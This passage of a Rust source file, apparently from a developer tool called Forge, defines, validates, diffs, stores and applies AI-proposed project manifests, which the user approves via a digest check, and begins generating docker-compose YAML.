//! Project manifests (v2): how a repo runs (services, ports, scaling, env groups; v2 sections: runtimes, system
//! packages, resources, hardware, artefacts), proposed by Claude after reading the repo (MCP `propose_manifest`) and
//! applied by the user in Forge once they've seen the diff. Kept in Forge's database only, never in the repo. Names,
//! ports, commands and reasons: never an env value (unknown fields, such as a stray `value`, are refused).
//! Also docker-compose.yml from what Forge knows of a project (MCP `export_compose`), written by hand.

use super::preflight::Found;
use crate::engine::Engine;
use crate::store::Service;
use rusqlite::OptionalExtension;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

pub const ENV_GROUPS: &[&str] = &["database", "cache", "queue", "search", "storage", "aws", "auth", "ai", "email", "payments", "frontend", "observability", "third-party", "app", "other"];

fn d_dot() -> String {
    ".".into()
}
fn d_app() -> String {
    "app".into()
}
fn d_true() -> bool {
    true
}
fn d_gateway() -> String {
    "gateway".into()
}
fn d_8080() -> u16 {
    8080
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq, Default)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Scaling {
    pub horizontal: bool,
    pub reason: String,
    #[serde(default)]
    pub sticky: bool,
    #[serde(default)]
    pub websockets: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub max_replicas: Option<u8>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct ExtraPort {
    pub port: u16,
    pub purpose: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Limits {
    #[serde(default)]
    pub cpus: Option<f64>,
    #[serde(default)]
    pub memory_mb: Option<u64>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct MService {
    pub name: String,
    #[serde(default = "d_dot")]
    pub cwd: String,
    pub command: String,
    #[serde(default = "d_app")]
    pub kind: String,
    #[serde(default)]
    pub framework: Option<String>,
    #[serde(default)]
    pub frontend: bool,
    #[serde(default)]
    pub port: Option<u16>,
    #[serde(default)]
    pub extra_ports: Vec<ExtraPort>,
    #[serde(default)]
    pub health_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub startup_seconds: Option<u32>,
    #[serde(default)]
    pub depends_on: Vec<String>,
    pub scaling: Scaling,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub resources: Option<Limits>,
    #[serde(default)]
    pub notes: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runner: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct MEnv {
    pub name: String,
    pub group: String,
    #[serde(default)]
    pub services: Vec<String>,
    #[serde(default = "d_true")]
    pub required: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub local_override: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub note: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Route {
    pub path: String,
    pub service: String,
    #[serde(default)]
    pub strip_prefix: bool,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Gateway {
    #[serde(default = "d_gateway")]
    pub name: String,
    #[serde(default = "d_8080")]
    pub port: u16,
    pub routes: Vec<Route>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Runtime {
    pub tool: String,
    pub version: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct SystemPackage {
    pub name: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub apt: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dnf: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pacman: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub brew: Option<String>,
    pub reason: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct MResource {
    pub kind: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub version: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub extensions: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub env_name: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Hardware {
    pub kind: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub value: Option<Value>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Artefact {
    pub name: String,
    pub kind: String,
    #[serde(default = "d_dot")]
    pub cwd: String,
    pub command: String,
    pub output: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
pub struct Manifest {
    /// 1 or 2 in; always 2 out.
    pub version: u8,
    pub summary: String,
    pub services: Vec<MService>,
    #[serde(default)]
    pub env: Vec<MEnv>,
    #[serde(default)]
    pub setup: Vec<String>,
    #[serde(default)]
    pub gateway: Option<Gateway>,
    #[serde(default)]
    pub runtimes: Vec<Runtime>,
    #[serde(default)]
    pub system_packages: Vec<SystemPackage>,
    #[serde(default)]
    pub resources: Vec<MResource>,
    #[serde(default)]
    pub hardware: Vec<Hardware>,
    #[serde(default)]
    pub artefacts: Vec<Artefact>,
}

pub fn is_slug(s: &str) -> bool {
    !s.is_empty() && s.len() <= 63 && s.bytes().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'-') && !s.starts_with('-')
}

fn rel_path_ok(p: &str) -> bool {
    !p.is_empty() && p.len() <= 500 && !p.starts_with('/') && !p.starts_with('\\') && !p.contains(':') && !p.split(['/', '\\']).any(|c| c == "..")
}

/// Catalog kinds (containers.rs) and their aliases.
pub fn catalog_kind(k: &str) -> Option<&'static str> {
    let k = match k {
        "postgresql" | "pg" | "pgvector" | "postgis" => "postgres",
        "redis" | "keydb" | "dragonfly" => "valkey",
        "mongodb" => "mongo",
        "mariadb" => "mysql",
        "smtp" | "email" | "mail" | "mailhog" => "mailpit",
        "rabbit" | "amqp" => "rabbitmq",
        "meili" => "meilisearch",
        x => x,
    };
    crate::containers::kind(k).map(|x| x.kind)
}

/// The setting a resource fills: its own, else the default for its kind.
pub fn resource_env(kind: &str, env: Option<&str>) -> Option<String> {
    env.map(String::from).or_else(|| catalog_kind(kind).map(|k| crate::engine::default_env_name(k).to_string()))
}

fn twice<T: PartialEq + Clone>(xs: &[T]) -> Option<T> {
    xs.iter().enumerate().find(|(i, x)| xs[..*i].contains(x)).map(|(_, x)| x.clone())
}

/// Parses and checks a manifest: the manifest (v2), or every problem in plain words.
pub fn parse(v: &Value) -> Result<Manifest, Vec<String>> {
    let mut m: Manifest = serde_json::from_value(v.clone()).map_err(|e| vec![e.to_string()])?;
    let issues = validate(&m);
    if !issues.is_empty() {
        return Err(issues);
    }
    m.version = 2;
    Ok(m)
}

pub fn validate(m: &Manifest) -> Vec<String> {
    let mut out = vec![];
    if m.version != 1 && m.version != 2 {
        out.push("version must be 1 or 2".into());
    }
    if m.summary.trim().is_empty() || m.summary.len() > 1000 {
        out.push("summary: two or three sentences (up to 1000 characters)".into());
    }
    if m.services.is_empty() || m.services.len() > 20 {
        out.push("services: 1 to 20".into());
    }
    let names: Vec<String> = m.services.iter().map(|s| s.name.clone()).collect();
    if let Some(d) = twice(&names) {
        out.push(format!("service {d} appears twice"));
    }
    for s in &m.services {
        if !is_slug(&s.name) {
            out.push(format!("service name {}: lower-case letters, digits and dashes", s.name));
        }
        if !rel_path_ok(&s.cwd) {
            out.push(format!("{}: cwd must be a folder inside the repo", s.name));
        }
        if s.command.trim().is_empty() || s.command.len() > 1000 {
            out.push(format!("{}: a dev command is required", s.name));
        }
        if !["app", "worker", "cron"].contains(&s.kind.as_str()) {
            out.push(format!("{}: kind is app, worker or cron", s.name));
        }
        if s.health_path.as_ref().is_some_and(|h| !h.starts_with('/')) {
            out.push(format!("{}: healthPath starts with /", s.name));
        }
        if s.scaling.reason.trim().is_empty() {
            out.push(format!("{}: scaling.reason says why (one line)", s.name));
        }
        if s.runner.as_ref().is_some_and(|r| !["host", "container", "devcontainer"].contains(&r.as_str())) {
            out.push(format!("{}: runner is host, container or devcontainer", s.name));
        }
        for d in &s.depends_on {
            if !names.contains(d) {
                out.push(format!("{} depends on unknown {d}", s.name));
            }
        }
    }
    if m.services.iter().filter(|s| s.frontend).count() > 1 {
        out.push("at most one service is the frontend".into());
    }
    let mut ports: Vec<u16> = m.services.iter().flat_map(|s| s.port.into_iter().chain(s.extra_ports.iter().map(|x| x.port))).collect();
    if let Some(g) = &m.gateway {
        ports.push(g.port);
    }
    if let Some(p) = twice(&ports) {
        out.push(format!("port {p} is used twice"));
    }
    for e in &m.env {
        if !crate::vault::valid_name(&e.name) {
            out.push(format!("{} isn't an env var name", e.name));
        }
        if !ENV_GROUPS.contains(&e.group.as_str()) {
            out.push(format!("{}: group is one of {}", e.name, ENV_GROUPS.join(", ")));
        }
        for s in &e.services {
            if !names.contains(s) {
                out.push(format!("{} names unknown service {s}", e.name));
            }
        }
    }
    if let Some(g) = &m.gateway {
        if names.contains(&g.name) {
            out.push(format!("the gateway's name {} is a service's", g.name));
        }
        let paths: Vec<String> = g.routes.iter().map(|r| r.path.clone()).collect();
        if let Some(p) = twice(&paths) {
            out.push(format!("route {p} appears twice"));
        }
        for r in &g.routes {
            if !r.path.starts_with('/') || (r.path.len() > 1 && r.path.ends_with('/')) {
                out.push(format!("route {}: a path like /users (leading slash, no trailing one)", r.path));
            }
            match m.services.iter().find(|s| s.name == r.service) {
                None => out.push(format!("route {} goes to unknown {}", r.path, r.service)),
                Some(s) if s.port.is_none() => out.push(format!("route {} goes to {}, which has no port", r.path, r.service)),
                _ => {}
            }
        }
    }
    if let Some(t) = twice(&m.runtimes.iter().map(|r| r.tool.clone()).collect::<Vec<_>>()) {
        out.push(format!("runtime {t} appears twice"));
    }
    for p in &m.system_packages {
        if p.apt.is_none() && p.dnf.is_none() && p.pacman.is_none() && p.brew.is_none() {
            out.push(format!("system package {} names no package (apt, dnf, pacman or brew)", p.name));
        }
    }
    let mut envs = vec![];
    for r in &m.resources {
        if catalog_kind(&r.kind).is_none() {
            out.push(format!("resource {} isn't a kind Forge provisions ({})", r.kind, crate::containers::KINDS.iter().map(|k| k.kind).collect::<Vec<_>>().join(", ")));
        }
        if let Some(e) = resource_env(&r.kind, r.env_name.as_deref()) {
            envs.push(e);
        }
    }
    if let Some(e) = twice(&envs) {
        out.push(format!("two resources fill {e}"));
    }
    for h in &m.hardware {
        if !["nvidia-gpu", "min-memory-gb", "min-cpus", "min-disk-gb", "arch", "os"].contains(&h.kind.as_str()) {
            out.push(format!("hardware {} isn't one Forge knows", h.kind));
        } else if h.kind.starts_with("min-") && !h.value.as_ref().is_some_and(|v| v.is_number()) {
            out.push(format!("hardware {} needs a number", h.kind));
        } else if (h.kind == "arch" || h.kind == "os") && !h.value.as_ref().is_some_and(|v| v.is_string()) {
            out.push(format!("hardware {} needs a name", h.kind));
        }
    }
    for a in &m.artefacts {
        if !["android", "ios", "desktop", "web-static"].contains(&a.kind.as_str()) {
            out.push(format!("artefact {}: kind is android, ios, desktop or web-static", a.name));
        }
        if names.contains(&a.name) {
            out.push(format!("artefact {} is a service's name", a.name));
        }
    }
    out
}

/// The manifest's needs as requirements (preflight): runtimes, system packages, services, hardware.
pub fn needs(m: &Manifest, f: &mut Found) {
    for r in &m.runtimes {
        f.add("runtime", &r.tool, Some(&r.version), "Forge manifest", None, "runtimes in the setup manifest");
    }
    for p in &m.system_packages {
        f.add("system-lib", &p.name, None, "Forge manifest", None, &p.reason);
        if let Some(r) = f.0.iter_mut().find(|r| r.id == format!("syslib:{}", p.name)) {
            for (k, v) in [("apt", &p.apt), ("dnf", &p.dnf), ("pacman", &p.pacman), ("brew", &p.brew)] {
                if let Some(v) = v {
                    r.packages.insert(k.into(), v.clone());
                }
            }
        }
    }
    for r in &m.resources {
        let k = catalog_kind(&r.kind).unwrap_or(&r.kind).to_string();
        f.add("service", &k, None, "Forge manifest", None, &format!("resources in the setup manifest{}", r.env_name.as_ref().map(|e| format!(" ({e})")).unwrap_or_default()));
    }
    for h in &m.hardware {
        let v = h.value.as_ref().map(|v| v.as_str().map(String::from).unwrap_or_else(|| v.to_string()));
        f.add("hardware", &h.kind, v.as_deref(), "Forge manifest", None, h.reason.as_deref().unwrap_or("hardware in the setup manifest"));
    }
}

// diff -----------------------------------------------------------------------------------------------------------------

fn show<T: ToString>(v: Option<T>) -> String {
    v.map(|x| x.to_string()).filter(|s| !s.is_empty()).unwrap_or_else(|| "-".into())
}

/// Service by service, what applying the manifest changes: add, update (field by field), same, keep (Forge has it,
/// the manifest doesn't name it: left alone).
pub fn diff(current: &[Service], m: &Manifest) -> Vec<Value> {
    let mut out = vec![];
    for ms in &m.services {
        let kind = if ms.kind == "cron" { "worker" } else { ms.kind.as_str() };
        let want = [("cwd", ms.cwd.clone()), ("command", ms.command.clone()), ("kind", kind.to_string()), ("framework", show(ms.framework.as_deref())), ("port", show(ms.port))];
        match current.iter().find(|c| c.name == ms.name) {
            None => out.push(json!({"name": ms.name, "change": "add", "fields": want.iter().map(|(f, to)| json!({"field": f, "from": "-", "to": to})).collect::<Vec<_>>()})),
            Some(c) => {
                let have = [("cwd", c.cwd.clone()), ("command", c.command.clone()), ("kind", c.kind.clone()), ("framework", show(c.framework.as_deref())), ("port", show(c.port))];
                let fields: Vec<Value> = want.iter().zip(have.iter()).filter(|(w, h)| w.1 != h.1).map(|(w, h)| json!({"field": w.0, "from": h.1, "to": w.1})).collect();
                out.push(json!({"name": ms.name, "change": if fields.is_empty() { "same" } else { "update" }, "fields": fields}));
            }
        }
    }
    for c in current {
        if !m.services.iter().any(|s| s.name == c.name) {
            out.push(json!({"name": c.name, "change": "keep", "fields": []}));
        }
    }
    out
}

/// The v2 sections item by item (Forge v3 keeps them with the manifest: preflight reads them, Make it work provisions
/// the resources).
pub fn extras(e: &Engine, project: &str, m: &Manifest) -> Vec<Value> {
    let sids: Vec<String> = e.store.services(Some(project)).into_iter().map(|s| s.id).collect();
    let have: Vec<String> = e.store.edges(Some(project)).into_iter().filter(|x| sids.contains(&x.service_id)).map(|x| x.env_name).collect();
    let mut out = vec![];
    for r in &m.runtimes {
        out.push(json!({"section": "runtimes", "name": r.tool, "change": "note", "from": "-", "to": r.version}));
    }
    for r in &m.resources {
        let env = resource_env(&r.kind, r.env_name.as_deref()).unwrap_or(r.kind.clone());
        let kind = catalog_kind(&r.kind).unwrap_or(&r.kind);
        let to = [Some(kind.to_string()), r.version.clone(), r.extensions.as_ref().filter(|x| !x.is_empty()).map(|x| format!("+{}", x.join(",")))].into_iter().flatten().collect::<Vec<_>>().join(" ");
        out.push(json!({"section": "resources", "name": env, "change": if have.contains(&env) { "same" } else { "add" }, "from": if have.contains(&env) { kind } else { "-" }, "to": to}));
    }
    for p in &m.system_packages {
        let to = [p.apt.as_ref().map(|x| format!("apt {x}")), p.dnf.as_ref().map(|x| format!("dnf {x}")), p.pacman.as_ref().map(|x| format!("pacman {x}")), p.brew.as_ref().map(|x| format!("brew {x}"))].into_iter().flatten().collect::<Vec<_>>().join(" / ");
        out.push(json!({"section": "systemPackages", "name": p.name, "change": "note", "from": "-", "to": to}));
    }
    for h in &m.hardware {
        out.push(json!({"section": "hardware", "name": h.kind, "change": "note", "from": "-", "to": h.value.as_ref().map(|v| v.as_str().map(String::from).unwrap_or(v.to_string())).unwrap_or("yes".into())}));
    }
    for a in &m.artefacts {
        out.push(json!({"section": "artefacts", "name": a.name, "change": "note", "from": "-", "to": format!("{}: {} -> {}", a.kind, a.command, a.output)}));
    }
    if let Some(g) = &m.gateway {
        let routes = g.routes.iter().map(|r| format!("{} -> {}{}", r.path, r.service, if r.strip_prefix { " (stripped)" } else { "" })).collect::<Vec<_>>().join(", ");
        out.push(json!({"section": "gateway", "name": g.name, "change": "note", "from": "-", "to": format!(":{} {routes} (kept with the manifest: Forge v3 doesn't run gateways yet)", g.port)}));
    }
    out
}

/// Ports in the manifest that clash. Only a clash that is real now blocks applying: a service of another project that
/// is running (or starting) right now, or another service of the same proposed setup. A project that is not running
/// is a note ("ai-workflow also uses 3000 (not running now)"): the engine moves a busy port at start. An extra port
/// only ever warns.
pub fn conflicts(e: &Engine, project: &str, m: &Manifest) -> Vec<Value> {
    use crate::supervisor::State;
    let others: Vec<(u16, String, bool, String)> = e
        .store
        .services(None)
        .into_iter()
        .filter(|s| s.project_id != project)
        .filter_map(|s| {
            let running = e.sup.status(&s.project_id, &s.name).is_some_and(|st| matches!(st.state, State::Running | State::Starting));
            let name = e.project(&s.project_id).map(|p| p.name).unwrap_or_else(|_| s.project_id.clone());
            s.port.map(|p| (p, format!("{} / {}", s.project_id, s.name), running, name))
        })
        .collect();
    let mut out = vec![];
    let mut seen: Vec<(u16, &str)> = vec![];
    for s in &m.services {
        for (port, own) in s.port.into_iter().map(|p| (p, true)).chain(s.extra_ports.iter().map(|x| (x.port, false))) {
            if own {
                if let Some((_, first)) = seen.iter().find(|(p, _)| *p == port) {
                    out.push(json!({"service": s.name, "port": port, "usedBy": format!("{} / {first} (this same setup)", project), "blocking": true, "running": false,
                        "note": format!("{first} and {} both want {port} in this setup: give one of them another port", s.name)}));
                    continue;
                }
                seen.push((port, s.name.as_str()));
            }
            if let Some((_, by, running, pname)) = others.iter().filter(|(p, ..)| *p == port).max_by_key(|(_, _, r, _)| *r) {
                let blocking = own && *running;
                let note = if *running { format!("{pname} is running now and uses {port}") } else { format!("{pname} also uses {port} (not running now)") };
                out.push(json!({"service": s.name, "port": port, "usedBy": by, "blocking": blocking, "running": running, "note": note}));
            }
        }
    }
    out
}

// storage --------------------------------------------------------------------------------------------------------------

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Stored {
    pub id: String,
    pub status: String,
    pub manifest: Value,
    pub created_at: i64,
    pub decided_at: Option<i64>,
}

fn latest(e: &Engine, project: &str, status: &str) -> Option<Stored> {
    e.store
        .with(|c| {
            c.query_row(
                "SELECT id, status, manifest, created_at, decided_at FROM project_manifests WHERE project_id=? AND status=? ORDER BY created_at DESC, rowid DESC LIMIT 1",
                [project, status],
                |r| {
                    let text: String = r.get(2)?;
                    Ok(Stored { id: r.get(0)?, status: r.get(1)?, manifest: serde_json::from_str(&text).unwrap_or(Value::Null), created_at: r.get(3)?, decided_at: r.get(4)? })
                },
            )
            .optional()
        })
        .ok()
        .flatten()
}

/// The manifest Forge runs a project by, if one was applied.
pub fn applied(e: &Engine, project: &str) -> Option<Manifest> {
    latest(e, project, "applied").and_then(|s| serde_json::from_value(s.manifest).ok())
}

pub fn view(e: &Engine, project: &str) -> Result<Value, String> {
    let p = e.project(project)?;
    let applied = latest(e, &p.id, "applied");
    let proposed = latest(e, &p.id, "proposed").map(|s| {
        let m: Option<Manifest> = serde_json::from_value(s.manifest.clone()).ok();
        let (d, x, c) = match &m {
            Some(m) => (diff(&e.store.services(Some(&p.id)), m), extras(e, &p.id, m), conflicts(e, &p.id, m)),
            None => (vec![], vec![], vec![]),
        };
        let mut v = json!(s);
        v["diff"] = json!(d);
        v["extras"] = json!(x);
        v["conflicts"] = json!(c);
        v
    });
    Ok(json!({"projectId": p.id, "applied": applied, "proposed": proposed}))
}

/// Stores a proposal (an earlier pending one is superseded). Returns the view with its diff.
pub fn propose(e: &Engine, project: &str, raw: &Value) -> Result<Value, (u16, String)> {
    let p = e.project(project).map_err(|x| (404, x))?;
    let m = parse(raw).map_err(|issues| (400, format!("the manifest doesn't hold together: {}", issues.join("; "))))?;
    let now = crate::store::now();
    let id = format!("m-{}", crate::vault::hex(&crate::vault::random_bytes::<8>()));
    let text = serde_json::to_string(&m).map_err(|x| (500, x.to_string()))?;
    e.store
        .with(|c| {
            c.execute("UPDATE project_manifests SET status='superseded', decided_at=?1 WHERE project_id=?2 AND status='proposed'", rusqlite::params![now, p.id])?;
            c.execute("INSERT INTO project_manifests(id, project_id, status, manifest, created_at) VALUES(?,?,'proposed',?,?)", rusqlite::params![id, p.id, text, now])
        })
        .map_err(|x| (500, x))?;
    e.store.add_event("manifest.proposed", Some(&p.id), None, &format!("{}: a new setup was proposed ({} services, {} env vars): review it in Forge", p.name, m.services.len(), m.env.len()));
    e.bump();
    view(e, &p.id).map_err(|x| (500, x))
}

/// What the person saw of a proposal: the digest the window computes over the manifest it showed, and the engine
/// again over the one it applies (REVIEW-3 T2).
pub fn digest(manifest: &Value) -> String {
    crate::vault::hex(ring::digest::digest(&ring::digest::SHA256, serde_json::to_string(manifest).unwrap_or_default().as_bytes()).as_ref())
}

/// Writes the proposal's services into Forge (adds missing ones, updates the rest; services it doesn't name stay),
/// then marks it applied. Refused while one of its ports is another project's. `seen`: the proposal's id and
/// `digest` of what the window showed; the person's Apply approves those commands, so anything else (a newer
/// proposal, a changed one, none named) is refused (REVIEW-3 T2). `None` only for Forge's own callers that apply
/// the proposal they just made.
pub fn apply(e: &Engine, project: &str, restart: bool, seen: Option<(&str, &str)>) -> Result<Value, (u16, String)> {
    let p = e.project(project).map_err(|x| (404, x))?;
    let st = latest(e, &p.id, "proposed").ok_or((409, "no proposed setup to apply".to_string()))?;
    if let Some((id, d)) = seen
        && (id != st.id || d != digest(&st.manifest))
    {
        return Err((409, "The proposed setup changed since you opened it. Review it again before you apply it.".into()));
    }
    let m: Manifest = serde_json::from_value(st.manifest.clone()).map_err(|x| (409, format!("the proposal no longer reads as a manifest: {x}")))?;
    let blocking: Vec<String> = conflicts(e, &p.id, &m).into_iter().filter(|c| c["blocking"] == true).map(|c| format!("{} ({}; {})", c["port"], c["service"].as_str().unwrap_or(""), c["usedBy"].as_str().unwrap_or(""))).collect();
    if !blocking.is_empty() {
        return Err((409, format!("ports already used: {}", blocking.join(", "))));
    }
    let current = e.store.services(Some(&p.id));
    let d = diff(&current, &m);
    for ms in &m.services {
        let old = current.iter().find(|c| c.name == ms.name);
        let s = Service {
            id: old.map(|o| o.id.clone()).unwrap_or_else(|| format!("{}:{}", p.id, ms.name)),
            project_id: p.id.clone(),
            name: ms.name.clone(),
            kind: if ms.kind == "cron" { "worker".into() } else { ms.kind.clone() },
            command: ms.command.clone(),
            cwd: ms.cwd.clone(),
            port: ms.port,
            framework: ms.framework.clone(),
            stack: old.and_then(|o| o.stack.clone()),
            internal_only: old.is_some_and(|o| o.internal_only),
        };
        e.store.upsert_service(&s).map_err(|x| (500, x))?;
    }
    let now = crate::store::now();
    e.store
        .with(|c| {
            c.execute("UPDATE project_manifests SET status='superseded', decided_at=?1 WHERE project_id=?2 AND status='applied'", rusqlite::params![now, p.id])?;
            c.execute("UPDATE project_manifests SET status='applied', decided_at=?1 WHERE id=?2", rusqlite::params![now, st.id])
        })
        .map_err(|x| (500, x))?;
    let changed: Vec<String> = d.iter().filter(|x| x["change"] == "add" || x["change"] == "update").filter_map(|x| x["name"].as_str().map(String::from)).collect();
    e.store.add_event("manifest.applied", Some(&p.id), None, &format!("{}: setup applied{}", p.name, if changed.is_empty() { " (nothing changed)".into() } else { format!(" ({} changed)", changed.join(", ")) }));
    e.bump();
    if restart {
        let _ = e.stop(&p.id, None);
        e.start(&p.id, None, None).map_err(|x| (502, format!("Setup applied, but {} didn't start: {x}", p.name)))?;
    }
    view(e, &p.id).map_err(|x| (500, x))
}

pub fn reject(e: &Engine, project: &str) -> Result<Value, (u16, String)> {
    let p = e.project(project).map_err(|x| (404, x))?;
    let now = crate::store::now();
    let n = e.store.with(|c| c.execute("UPDATE project_manifests SET status='rejected', decided_at=?1 WHERE project_id=?2 AND status='proposed'", rusqlite::params![now, p.id])).map_err(|x| (500, x))?;
    if n == 0 {
        return Err((409, "no proposed setup".into()));
    }
    e.store.add_event("manifest.rejected", Some(&p.id), None, &format!("{}: proposed setup rejected", p.name));
    e.bump();
    view(e, &p.id).map_err(|x| (500, x))
}

// docker-compose.yml ---------------------------------------------------------------------------------------------------

fn q(s: &str) -> String {
    serde_json::to_string(s).unwrap_or_default()
}

/// Images for the databases Forge knows, as Compose runs them next to the app (no password in the file).
type Db = (&'static str, &'static str, &'static str, u16, &'static [(&'static str, &'static str)]);

fn db_service(kind: &str) -> Option<Db> {
    // (image, volume path, password env name in the container, port, clear env)
    Some(match kind {
        "postgres" => ("pgvector/pgvector:pg17", "/var/lib/postgresql/data", "POSTGRES_PASSWORD", 5432, &[("POSTGRES_USER", "app"), ("POSTGRES_DB", "app")]),
        "mysql" => ("mysql:8.4", "/var/lib/mysql", "MYSQL_PASSWORD", 3306, &[("MYSQL_USER", "app"), ("MYSQL_DATABASE", "app"), ("MYSQL_RANDOM_ROOT_PASSWORD", "yes")]),
        "mongo" => ("mongo:8", "/data/db", "MONGO_INITDB_ROOT_PASSWORD", 27017, &[("MONGO_INITDB_ROOT_USERNAME", "app")]),
        "valkey" => ("valkey/valkey:8.1-alpine", "/data", "", 6379, &[]),
        "rabbitmq" => ("rabbitmq:4-management-alpine", "/var/lib/rabbitmq", "RABBITMQ_DEFAULT_PASS", 5672, &[("RABBITMQ_DEFAULT_USER", "app")]),
        "nats" => ("nats:2-alpine", "/data", "", 4222, &[]),
        "meilisearch" => ("getmeili/meilisearch:v1.15", "/meili_data", "MEILI_MASTER_KEY", 7700, &[("MEILI_NO_ANALYTICS", "true")]),
        "mailpit" => ("axllent/mailpit:v1.31", "/data", "", 1025, &[("MP_DATABASE", "/data/mailpit.db")]),
        "clickhouse" => ("clickhouse/clickhouse-server:25.8-alpine", "/var/lib/clickhouse", "CLICKHOUSE_PASSWORD", 8123, &[("CLICKHOUSE_USER", "app")]),
        _ => return None,
    })
}

fn base_image(stack: &str) -> Option<&'static str> {
    match stack {
        "node" => Some("node:lts-slim"),
        "python" => Some("python:3.12-slim"),
        "go" => Some("golang:1"),
        "ruby" => Some("ruby:3.3"),
        "php" => Some("php:8.3-cli"),
        "rust" => Some("rust:1"),
        "java" => Some("maven:3-eclipse-temurin-21"),
        "elixir" => Some("elixir:1.18"),
        _ => None,
    }
}

/// The dev command as a container runs it: deps installed first (the folder is mounted, not built), listening on
/// every interface instead of the loopback.
pub fn container_command(stack: &str, framework: Option<&str>, command: &str, port: Option<u16>) -> String {
    let fw = framework.unwrap_or("").to_lowercase();
    let sep = if command.starts_with("npm run ") || command.starts_with("pnpm run ") || command.starts_with("bun run ") { " --" } else { "" };
    let cmd = match port {
        Some(p) if ["vite", "astro", "nuxt", "sveltekit", "angular"].contains(&fw.as_str()) => format!("{command}{sep} --host 0.0.0.0 --port {p}"),
        Some(p) if fw == "next" => format!("{command}{sep} -H 0.0.0.0 -p {p}"),
        _ => command.replace("--host 127.0.0.1", "--host 0.0.0.0").replace("--host=127.0.0.1", "--host=0.0.0.0").replace("runserver 127.0.0.1:", "runserver 0.0.0.0:").replace("-b 127.0.0.1", "-b 0.0.0.0"),
    };
    let install = if command.starts_with("pnpm") {
        "corepack enable && pnpm install"
    } else if command.starts_with("yarn") {
        "corepack enable && yarn install"
    } else if command.starts_with("bun") {
        "npm install -g bun && bun install"
    } else {
        "npm install"
    };
    match stack {
        "node" => format!("{install} && {cmd}"),
        "python" if !command.starts_with("uv ") => format!("(test -f requirements.txt && pip install -r requirements.txt || true) && {cmd}"),
        "python" => format!("pip install uv && {cmd}"),
        _ => cmd,
    }
}

/// One service of the YAML.
pub struct CService {
    pub name: String,
    pub cwd: String,
    pub stack: String,
    pub framework: Option<String>,
    pub command: String,
    pub port: Option<u16>,
    pub extra_ports: Vec<u16>,
    pub frontend: bool,
    pub env: Vec<(String, bool)>, // (name, required)
    pub depends_on: Vec<(String, bool)>, // (name, has a port)
    pub health: Option<String>,
    pub startup: u32,
    pub limits: Option<Limits>,
    pub single: Option<String>,
    pub dockerfile: bool,
}

/// docker-compose.yml, by hand: services with their build or image, ports, env names passed through from the
/// environment Compose runs in (values never written), start order, health checks, limits, and the databases.
pub fn compose_yaml(project: &str, setup: &[String], services: &[CService], dbs: &[(String, String)]) -> String {
    let slug: String = crate::store::slug(project);
    let slug = if slug.is_empty() { "app".to_string() } else { slug };
    let mut l: Vec<String> = vec![
        format!("# {project}: docker-compose.yml generated by Forge from what it knows of the project."),
        "# Env values are not in this file: run it with them in the environment (an .env file next to it, or your".into(),
        "# secrets manager), e.g.  docker compose --env-file prod.env up -d".into(),
    ];
    if !setup.is_empty() {
        l.push("#".into());
        l.push("# Before the first start:".into());
        l.extend(setup.iter().map(|s| format!("#   - {s}")));
    }
    l.push(format!("name: {}", q(&slug)));
    l.push("services:".into());
    for s in services {
        let ctx = if s.cwd == "." { ".".to_string() } else { format!("./{}", s.cwd) };
        l.push(format!("  {}:", s.name));
        if let Some(r) = &s.single {
            l.push(format!("    # One copy only: {r}"));
        }
        if s.dockerfile {
            l.push("    build:".into());
            l.push(format!("      context: {}", q(&ctx)));
        } else if let Some(img) = base_image(&s.stack) {
            l.push(format!("    image: {}", q(img)));
            l.push("    working_dir: /app".into());
            l.push("    volumes:".into());
            l.push(format!("      - {}", q(&format!("{ctx}:/app"))));
